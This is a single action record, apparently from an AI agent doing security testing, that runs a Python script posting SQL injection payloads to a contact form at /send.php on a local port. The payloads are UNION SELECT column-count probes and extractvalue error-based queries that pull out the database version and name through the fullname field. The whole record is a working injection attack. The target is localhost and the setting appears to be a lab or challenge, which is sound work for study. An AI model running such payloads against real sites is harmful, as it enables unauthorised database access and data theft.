# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client\n\ndef post(fields):\n    import urllib.parse\n    body=urllib.parse.urlencode(fields)\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=15)\n    c.request('POST','/send.php',body,{'Content-Type':'application/x-www-form-urlencoded'})\n    r=c.getresponse(); b=r.read().decode(errors='replace'); c.close()\n    return r.status, ('Contact sent successfully' in b), len(b)\n\nbase={'email':'a@b.com','fullname':'test','phone':'123','subject':'t'}\n# UNION 探列数——尝试 INSERT 场景常用形式\nfor i in range(1,8):\n    p=\"test' UNION SELECT \"+','.join(str(j) for j in range(1,i+1))+\"-- \"\n    print('cols',i, post({**base,'fullname':p}))\n# OR 报错提取\nfor p in [\"test' OR extractvalue(1,concat(0x7e,version()))-- \",\n          \"test' OR extractvalue(1,concat(0x7e,database()))-- \",\n          \"test' AND extractvalue(1,concat(0x7e,database()))-- \"]:\n    print(repr(p[:50]), post({**base,'fullname':p}))\nPY"},"identifier":"union_column_probe"}
```

